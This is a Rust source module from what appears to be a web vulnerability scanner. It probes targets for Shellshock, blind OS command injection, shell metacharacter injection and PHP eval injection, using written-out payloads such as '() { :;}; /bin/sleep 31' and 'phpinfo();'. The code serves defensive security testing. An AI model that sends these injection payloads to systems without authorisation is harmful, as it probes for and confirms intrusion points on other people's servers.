//! Command and code execution probes: Bash environment variables, blind OS
//! command timing, shell metacharacter differential, PHP eval.

use super::{uri_path, Finding, FnInj, InjectionRule, Probe, Session};

type StartFn = fn(&mut Session) -> Vec<Probe>;
type OnFn = fn(&mut Session, u32) -> Vec<Probe>;

pub fn register(v: &mut Vec<Box<dyn InjectionRule>>) {
    let rules: [(&'static str, &'static str, bool, StartFn, OnFn); 4] = [
        (
            "bash-inject",
            "Bash Environment Variable Blind OS Injection Checks",
            true,
            bash_start,
            bash_on,
        ),
        (
            "command-injection",
            "Blind OS Command Injection Timing",
            false,
            cmd_start,
            cmd_on,
        ),
        (
            "shell-injection",
            "Shell Injection Checks",
            true,
            shell_start,
            shell_on,
        ),
        (
            "code-injection",
            "Eval Code Injection",
            true,
            code_start,
            code_on,
        ),
    ];
    for (id, name, enabled, start, on) in rules {
        v.push(Box::new(FnInj {
            id,
            name,
            enabled,
            start,
            on,
        }));
    }
}

/// Shared prologue: stop once the module failed, and flag a failed fetch.
fn should_skip(s: &mut Session, idx: u32) -> bool {
    if s.failed() {
        return true;
    }
    if s.res(idx).fetch_fail {
        s.set_failed();
        return true;
    }
    false
}

fn altered_probe(s: &Session, idx: u32, payload: &str) -> Vec<Probe> {
    s.altered(payload, false)
        .map(|req| Probe { index: idx, req })
        .into_iter()
        .collect()
}

// ---- Bash environment variable (Shellshock) ---------------------------------

const P_6271: &str =
    r"() { :; }; printf 'Content-Type: text/json\r\n\r\n%s vulnerable %s' 'VEGA123' 'VEGA123'";
const P_6278: &str = r"() { _; } >_[$($())] { printf 'Content-Type: text/html\r\n\r\n%s vulnerable %s' 'VEGA123' 'VEGA123'; }";
const P_SLEEP: &str = "() { :;}; /bin/sleep 31";

/// `(payload, header ("" = parameter value), echo check)`
const BASH: [(&str, &str, bool); 15] = [
    (P_6271, "EchoAttackFirst", true),
    (P_6271, "", true),
    (P_6271, "Referer", true),
    (P_6271, "Accept-Language", true),
    (P_6271, "Cookie", true),
    (P_6278, "User-Agent", true),
    (P_6278, "", true),
    (P_6278, "Referer", true),
    (P_6278, "Accept-Language", true),
    (P_6278, "Cookie", true),
    (P_SLEEP, "", false),
    (P_SLEEP, "User-Agent", false),
    (P_SLEEP, "Referer", false),
    (P_SLEEP, "Accept-Language", false),
    (P_SLEEP, "Cookie", false),
];

fn bash_start(s: &mut Session) -> Vec<Probe> {
    let mut req = s.altered_js("", true);
    req.add_header("User-Agent", P_6271);
    vec![Probe { index: 0, req }]
}

fn bash_next(s: &Session, idx: usize) -> Vec<Probe> {
    let (payload, header, _) = BASH[idx];
    let req = if header.is_empty() {
        s.altered_js(payload, false)
    } else {
        let mut r = s.raw_request("GET", None, Some(&s.full_path()));
        r.add_header(header, payload);
        r
    };
    vec![Probe {
        index: idx as u32,
        req,
    }]
}

fn bash_on(s: &mut Session, idx: u32) -> Vec<Probe> {
    if should_skip(s, idx) {
        return Vec::new();
    }
    s.incr_count();
    let (_, _, echo) = BASH[idx as usize];
    let detected = if echo {
        s.res(idx).body.contains("VEGA123 vulnerable VEGA123")
    } else {
        s.res(idx).elapsed_ms > 30_000
    };
    if detected {
        let mut p = uri_path(&s.req(idx).uri);
        if p.len() > 2 && p.ends_with('/') {
            p.pop();
        }
        let kind = if echo {
            "Executed Commands on Host"
        } else {
            "Blind Timing Analysis Checks"
        };
        let key = format!("vinfo-shell-inject:{p}:{}", s.param_name());
        let out = s.res(idx).body.clone();
        s.alert(Finding::new("vinfo-bash-inject", &p, key, out).detection(kind));
        return Vec::new();
    }
    if (idx as usize) + 1 < BASH.len() {
        return bash_next(s, idx as usize + 1);
    }
    Vec::new()
}

// ---- blind OS command timing ------------------------------------------------

fn cmd_payloads() -> Vec<(String, &'static str)> {
    let unix = ["; ", "\" ; ", "' ; ", "| ", "\"| ", "'| "];
    let win = ["", "\" "];
    let mut v: Vec<(String, &'static str)> = unix
        .iter()
        .map(|m| (format!("{m}/bin/sleep 31 ;"), "Linux/Unix"))
        .collect();
    v.extend(
        win.iter()
            .map(|m| (format!("{m}ping.exe -n 31 127.0.0.1"), "Windows")),
    );
    v
}

fn cmd_start(s: &mut Session) -> Vec<Probe> {
    if s.is_parametric() {
        altered_probe(s, 0, &cmd_payloads()[0].0)
    } else {
        Vec::new()
    }
}

fn cmd_on(s: &mut Session, idx: u32) -> Vec<Probe> {
    if should_skip(s, idx) {
        return Vec::new();
    }
    s.incr_count();
    let all = cmd_payloads();
    if s.res(idx).elapsed_ms > 30_000 {
        let p = uri_path(&s.req(idx).uri);
        let key = format!("vinfo-shell-inject:{p}:{}", s.param_name());
        let out = s.res(idx).body.clone();
        let f = Finding::new("vinfo-shell-inject", &p, key, out);
        s.alert(f.detection(&format!(
            "{} Blind Timing Analysis Checks",
            all[idx as usize].1
        )));
        return Vec::new();
    }
    match all.get(idx as usize + 1) {
        Some((cmd, _)) => altered_probe(s, idx + 1, cmd),
        None => Vec::new(),
    }
}

// ---- shell metacharacter differential ----------------------------------------

const SHELL: [&str; 9] = [
    "`true`",
    "`false`",
    "`uname`",
    "\"`true`\"",
    "\"`false`\"",
    "\"`uname`\"",
    "'true'",
    "'false'",
    "'uname'",
];

fn shell_start(s: &mut Session) -> Vec<Probe> {
    if !s.is_parametric() {
        return Vec::new();
    }
    SHELL
        .iter()
        .enumerate()
        .filter_map(|(i, p)| {
            s.altered(p, true).map(|req| Probe {
                index: i as u32,
                req,
            })
        })
        .collect()
}

fn shell_on(s: &mut Session, idx: u32) -> Vec<Probe> {
    if should_skip(s, idx) {
        return Vec::new();
    }
    if s.incr_count() < 9 {
        return Vec::new();
    }
    for base in [0u32, 3, 6] {
        let (a, b, c) = (base as i64, base as i64 + 1, base as i64 + 2);
        if s.fp_match(a, b) && !s.fp_match(a, c) {
            let p = uri_path(&s.req(base).uri);
            let key = format!("vinfo-shell-inject:{p}:{}:{base}", s.param_name());
            let msg = "responses to `true` and `false` are different than `uname`".to_string();
            s.alert(Finding::new("vinfo-shell-inject", &p, key, msg));
            s.response_check(base + 2);
        }
    }
    Vec::new()
}

// ---- PHP eval ---------------------------------------------------------------

const CODE: [&str; 2] = ["phpinfo();", "echo(str_repeat('vega',5));"];

fn code_start(s: &mut Session) -> Vec<Probe> {
    // The path test looks at the full URI, so URLs with a query string never qualify.
    if re!(r"\.php$").is_match(&s.ps.uri) {
        altered_probe(s, 0, CODE[0])
    } else {
        Vec::new()
    }
}

fn code_on(s: &mut Session, idx: u32) -> Vec<Probe> {
    if should_skip(s, idx) {
        return Vec::new();
    }
    s.incr_count();
    let body = s.res(idx).body.clone();
    if re!(r#"<h1 class="p">PHP Version [0-9.]+</h1>"#).is_match(&body)
        || body.contains("vegavegavegavegavega")
    {
        let p = uri_path(&s.req(idx).uri);
        let key = format!("vinfo-code-inject:{p}:{}", s.param_name());
        s.alert(Finding::new("vinfo-code-inject", &p, key, body).detection("Response Checks"));
        return Vec::new();
    }
    match CODE.get(idx as usize + 1) {
        Some(c) => altered_probe(s, idx + 1, c),
        None => Vec::new(),
    }
}
